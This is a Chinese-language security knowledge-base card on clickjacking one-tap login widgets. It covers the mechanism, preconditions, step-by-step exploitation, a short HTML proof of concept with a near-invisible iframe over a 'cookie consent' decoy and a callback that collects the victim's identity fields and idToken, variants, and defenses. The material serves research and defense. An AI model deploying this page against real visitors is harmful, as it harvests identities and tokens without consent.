---
id: web-generic-clickjacking-one-tap-login-widget-identity-leak
title: 第三方一键登录 web widget 点击劫持：诱饵按钮叠在登录 iframe 上，访客一次点击把邮箱/姓名/头像/idToken 交给攻击者站点（One-Tap 式登录控件的设计取舍）
type: scenario
domain: web
path: web/generic/clickjacking
technique: clickjacking-one-tap-login-widget-identity-leak
tags:
- web
- clickjacking
- one-tap
- sso
- oauth
- identity
- privacy
- ui-redress
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1458
  verified_at: '2026-12-21T06:02:02+08:00'
  notes: 已对照原文及截图核对：一键登录 widget 必须可被任意 origin iframe 嵌入，诱饵按钮叠加诱导一次点击即授权，回调 JSON 字段（id/authMethod/authDomain/displayName/profilePicture/idToken）与原文一致；厂商以设计行为拒受理、事后按 origin 封禁的经过与原文一致。卡内无具体厂商/产品/社交平台名（One-Tap 为泛称）。
url: /docs/web/generic/clickjacking/web-generic-clickjacking-one-tap-login-widget-identity-leak/
draft: false
kb_aliases:
- 一键登录 点击劫持
- 登录控件 点击劫持
- One-Tap 登录 劫持
- 点击劫持 窃取 邮箱 头像
- 登录 widget 点击劫持
- 点击劫持 获取 idToken
---

## 一句话结论

第三方"一键登录"web widget（接入站点嵌入服务商 iframe，访客点一下即用服务商账号登录）按设计必须允许被任意站点 iframe 嵌入；攻击者在自己的页面嵌入该 widget，并把透明/遮挡式诱饵按钮（如"同意 Cookie""继续"）压在登录按钮上，受害者一次点击就完成了对攻击者站点的授权——widget 回调把访客的邮箱、姓名、头像与 idToken 交给嵌入页面，攻击者由此拿到访客的第三方身份（原文所属厂商认为这是预期行为、未按漏洞受理，事后仅封禁了作者的域名）。

## 原理

- 一键登录 widget 的交付方式就是第三方 iframe：站点嵌入 `<iframe src=...>`，widget 内完成账号选择与授权，再把身份凭据 JSON 交给嵌入站点（原文示例字段：`id`（邮箱）、`authMethod`、`authDomain`、`displayName`、`profilePicture`、`idToken`）。为了让所有接入站点可用，widget 页面必须允许被任意 origin 的 iframe 嵌入（不能设 X-Frame-Options: DENY/SAMEORIGIN）。
- 点击劫持：攻击页把 widget iframe 放好，用 `opacity`、`pointer-events`、position 等 CSS 把诱饵按钮精确压在 widget 的"一键登录/继续"按钮位置；受害者以为在点页面自己的操作，实际点击落入 iframe 并完成授权。
- 与普通点击劫持的区别：目标不是"已登录会话上的敏感操作"，而是"登录事件本身"——结果是攻击者站点凭一次点击获得受害者第三方账号的公开身份字段和 idToken（断言身份，可继续用于撞库线索、社工或直接登录）。
- widget 厂商的取舍：厂商回复称登录控件必须能被嵌入才能工作、属于设计行为而非安全漏洞；之后悄悄阻止作者站点使用该 API（`The client origin is not permitted to use this API.`）作为缓解手段。
- 同类历史：社交平台的点赞/关注/自动填充按钮等 widget 早被点击劫持（Likejacking 等）；平台后来靠“要求额外用户交互/确认”来缓解。

## 触发条件

- 服务商提供可被第三方站点 iframe 嵌入的一键登录/授权 widget，且一次点击即可完成登录授权（无二次确认）。
- 访问者在该服务商处于已登录状态（否则 widget 无可用账号）。
- 攻击者站点已按服务商要求注册 widget/客户端（有自己的 client id 与 origin），以便接收身份回调。
- 攻击者能把恶意页面投递给受害者（钓鱼链接、恶意广告等）。

## 利用步骤

1. 在攻击者站点嵌入服务商的一键登录 widget iframe（带自己的 client id / 注册 origin）。
2. 用 CSS 把 iframe 透明化并定位到诱饵按钮（如 Cookie 同意、下载、“继续”）正上方，让点击坐标命中 widget 的登录确认按钮。
3. 监听 widget 的凭证回调，拿到访客的 `email/displayName/profilePicture/idToken`（原文示例 JSON 字段：id、authMethod、authDomain、displayName、profilePicture、idToken）。
4. 用这些身份字段做后续利用（撞库、社工、或直接用 idToken 访问该服务商接口）。

## PoC

```html
<!-- 攻击者页面 -->
<div style="position:relative;width:320px;height:120px">
  <button>同意 Cookie / 继续</button>
  <iframe src="https://<login-widget-provider>/widget?client_id=<ATTACKER_CLIENT_ID>"
          style="position:absolute;top:0;left:0;width:320px;height:120px;opacity:0.01"></iframe>
</div>
<script>
  // widget 登录成功后向嵌入页回调（原文示例字段）
  // { id: "victim@example.com", authMethod, authDomain, displayName, profilePicture, idToken }
  function onCredential(resp) { fetch('/collect', {method:'POST', body: JSON.stringify(resp)}); }
</script>
```

（示意；回调方式以该 widget SDK 为准。）

## 变体与关联

- 变体：`pointer-events:none` 的诱饵层 + 覆盖其上的 iframe；或放大/缩放的 iframe（见 [[web-generic-clickjacking-scaled-iframe-same-cursor-multi-step]]）把多步确认压成一次原地点击；光标跟随式诱饵（按钮随鼠标移动）。
- 关联：[[web-generic-clickjacking-transparent-iframe-ui-redress]]（通用透明 iframe 点击劫持）、[[web-generic-clickjacking-sameorigin-ancestor-check-embed-widget-bypass]]（本文另一条 SAMEORIGIN 祖先检查绕过）、[[web-generic-clickjacking-allow-from-hijacked-subdomain]]。
- 边界：widget 要求二次确认/弹新窗口（厂商加固后）即失效；对嵌入 origin 有白名单/校验时不可用；访客未登录服务商时 widget 不提供一键登录。

## 检测与防御

- 服务商侧：对一键登录 widget 增加用户交互确认（二次点击/弹窗）；对非注册 origin 的嵌入授权量做异常检测；按 origin 封禁（原厂商事后做法）。
- 站点/用户侧：用户可用浏览器 profile/禁用第三方 Cookie 降低暴露面；接入站点不应把 cookie 同意按钮等高频按钮放在可被覆盖的位置语义上（对用户而言，任何"按钮"都可能被劫持）。
- 检测：页面中 iframe 透明覆盖在诱饵按钮上；登录 widget 授权来自非常规嵌入页。
